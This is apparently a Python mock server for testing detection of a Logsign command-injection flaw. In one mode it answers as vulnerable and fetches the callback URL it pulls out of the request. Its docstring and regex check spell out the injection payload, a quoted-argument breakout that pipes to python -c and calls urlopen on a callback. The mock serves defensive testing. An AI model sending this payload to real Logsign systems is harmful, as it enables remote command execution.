#!/usr/bin/env python3
"""Logsign mock — POST /api/log_browser/validate.

The mock runs no shell: for the injection shape the feed sends,
  logsign.raw" quit 2>&1 |python -c "import urllib.request as u;u.urlopen('<URL>')" #
it performs the HTTP GET of <URL> itself (what the injected command would do).
LOGSIGN_MODE:
  vuln     validate answers success; the injected command runs (callback performed)
  patched  validate requires a login (401)
  noexec   validate answers success but the file value is not passed to a shell
  echo     honeypot: answers 200 with the request body for every POST
"""
import json
import os
import re
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from mocklib import serve

MODE = os.environ.get("LOGSIGN_MODE", "patched")
CALLBACK = re.compile(r"urlopen\('([^']+)'\)")


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"

    def log_message(self, *args): pass

    def _send(self, code, body, ct="application/json"):
        if isinstance(body, str): body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ct)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self._send(200, "<html><body>Logsign</body></html>", "text/html")

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n).decode(errors="replace")
        if MODE == "echo":
            return self._send(200, raw, "text/plain")
        if self.path.split("?")[0] != "/api/log_browser/validate":
            return self._send(404, "{}")
        if MODE == "patched":
            return self._send(401, '{"message": "unauthorized", "success": false}')
        try:
            f = json.loads(raw).get("file", "")
        except ValueError:
            f = ""
        if MODE == "vuln":
            m = CALLBACK.search(f)
            if m and 'quit 2>&1 |python -c "' in f:
                try:
                    urllib.request.urlopen(m.group(1), timeout=5).read()
                except Exception:
                    pass
        self._send(200, '{"message": "success", "success": true}')


if __name__ == "__main__":
    serve(Handler, HTTPServer)
